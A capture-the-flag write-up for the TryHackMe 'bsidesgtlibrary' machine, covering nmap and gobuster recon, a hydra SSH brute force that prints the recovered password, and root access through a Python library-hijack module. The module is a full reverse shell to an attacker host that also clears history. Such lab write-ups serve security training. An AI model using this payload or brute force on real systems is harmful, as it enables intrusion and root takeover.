# bsidesgtlibrary

<!-- brain:report -->
- **Platform** TryHackMe
- **Difficulty** Easy
- **Source status** Documented

## Report overview

This case covers Unix host privilege boundaries and the artifacts that support those observations.

## Defensive takeaways

- Review the execution identity and writable paths of elevated host services, jobs and binaries.
- Record the source and timestamp of observed evidence and mark unverified conclusions separately.

## Defensive references

- [Unix host privilege review](../../../../defensive/techniques/host-privilege-review.md)
- [Evidence handling and artifact review](../../../../defensive/techniques/evidence-handling.md)

<!-- /brain:report -->

---


## Recon 
```bash
silent-scan $TARGET
nmap -sVC -p $TARGET -oN service
```
**Output**
```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Welcome to  Blog - Library Machine
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-robots.txt: 1 disallowed entry 
|_/
```


## On the main page we see 3 users: root, www-data and Anonymous which are 3 possible users of the victim host.

## Fuzzing
```bash
gobuster dir -u http://$TARGET -w /usr/share/wordlists/dirb/common.txt -x php,html,txt,bak,old,sql,log,conf,ini -t 50
```

**Output**
```text
images               (Status: 301) [Size: 317] [--> http://10.130.140.237/images/]
index.html           (Status: 200) [Size: 5439]
index.html           (Status: 200) [Size: 5439]
robots.txt           (Status: 200) [Size: 33]
robots.txt           (Status: 200) [Size: 33]
```

___

### We navigate to robots.txt
**Output**
```text
User-agent: rockyou 
Disallow: /
```

### HMM if we have 1 possible ssh user we can gain access to the host by brute forcing

```bash
hydra -L meliodas -P /usr/share/wordlists/rockyou.txt ssh://$TARGET -t 4 -V 
```

**Output**
```text
[22][ssh] host: 10.130.140.237   login: meliodas   password: iloveyou1
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-05-23 12:11:20
```
### SSH access confirmed
### Enumeration
```bash
ls 
ls -lha
cat user.txt
sudo -l
```

**Output**
```bash
meliodas@ubuntu:~$ cat bak.py 
#!/usr/bin/env python
import os
import zipfile

def zipdir(path, ziph):
    for root, dirs, files in os.walk(path):
        for file in files:
            ziph.write(os.path.join(root, file))

if __name__ == '__main__':
    zipf = zipfile.ZipFile('/var/backups/website.zip', 'w', zipfile.ZIP_DEFLATED)
    zipdir('/var/www/html', zipf)
    zipf.close()

User meliodas may run the following commands on ubuntu:
    (ALL) NOPASSWD: /usr/bin/python* /home/meliodas/bak.py
```

The recovered backup program is stored as [bak.py](../../../scripts/website-backup/bak.py).

### The python path checks the current directory first, so we can create a fake python library to hijack the module import

```bash
echo $PATH
```
### Creating malicious module zipfile.py
```python
import os
import pty
import socket

lhost = "$LHOST"
lport = 1337

ZIP_DEFLATED = 0

class ZipFile:
    def close(*args):
        return

    def write(*args):
        return

    def __init__(self, *args):
        return

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((lhost, lport))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
os.putenv("HISTFILE",'/dev/null')
pty.spawn("/bin/bash")
s.close()
```

The recorded module is stored as [zipfile-shim-root-shell.py](../../../scripts/website-backup/zipfile-shim-root-shell.py).

### Execution
```bash
sudo /usr/bin/python /home/meliodas/bak.py
whoami 
cat /root/root.txt
```

---

## Related Notes
- [nmap](../../../tools/recon/nmap.md)
- [gobuster](../../../tools/fuzz/gobuster.md)
- [hydra](../../../tools/creds/hydra.md)
- [python-library-hijack](../../../privesc/linux/python-library-hijack.md)
